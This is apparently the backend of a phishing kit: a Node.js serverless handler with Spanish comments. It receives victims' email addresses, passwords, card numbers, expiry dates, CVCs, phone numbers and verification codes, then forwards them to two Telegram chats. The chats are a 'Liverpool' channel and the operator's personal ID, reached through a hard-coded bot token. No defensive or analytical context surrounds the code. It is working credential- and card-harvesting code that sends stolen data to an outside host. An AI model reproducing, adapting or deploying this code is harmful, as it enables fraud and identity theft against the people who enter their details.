import fetch from "node-fetch";

export default async function handler(req, res) {
  // Configuración CORS
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("Access-Control-Allow-Methods", "POST, OPTIONS");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type");

  if (req.method === "OPTIONS") {
    return res.status(200).end();
  }

  if (req.method !== "POST") {
    return res.status(405).json({ error: "Método no permitido" });
  }

  try {
    const {
      fase,
      correo,
      contrasena,
      tarjeta,
      fecha,
      cvc,
      telefono,
      codigo
    } = req.body;

    // Validación mínima: al menos uno debe estar presente
    if (
      !correo &&
      !contrasena &&
      !tarjeta &&
      !fecha &&
      !cvc &&
      !telefono &&
      !codigo
    ) {
      return res.status(400).json({ error: "Datos incompletos" });
    }

    const TOKEN = "8203540857:AAHj7WWvj-Ni294xxJoX-G5v30AWiY5cBWA";
    const CHAT_ID_CANAL = "-1002965335971"; // Canal Liverpool
    const CHAT_ID_PERSONAL = "8364226732";   // Tu ID personal

    let textMessage = `🧩 *Datos recibidos - ${fase || "sin fase"}*\n\n`;

    if (correo) textMessage += `📧 Correo: ${correo}\n`;
    if (contrasena) textMessage += `🔐 Contraseña: ${contrasena}\n`;
    if (tarjeta) textMessage += `💳 Tarjeta: ${tarjeta}\n`;
    if (fecha) textMessage += `📆 Fecha: ${fecha}\n`;
    if (cvc) textMessage += `🔑 C.V.C: ${cvc}\n`;
    if (telefono) textMessage += `📱 Teléfono: ${telefono}\n`;
    if (codigo) textMessage += `🔢 Código: ${codigo}\n`;

    // Función para enviar a Telegram
    async function sendToChat(chatId) {
      await fetch(`https://api.telegram.org/bot${TOKEN}/sendMessage`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: chatId,
          text: textMessage,
          parse_mode: "Markdown"
        })
      });
    }

    // Envío
    await sendToChat(CHAT_ID_CANAL);
    await sendToChat(CHAT_ID_PERSONAL);

    return res.status(200).json({ success: true, message: "Datos enviados correctamente" });

  } catch (error) {
    console.error("Error al enviar a Telegram:", error);
    return res.status(500).json({ error: "Error interno" });
  }
}
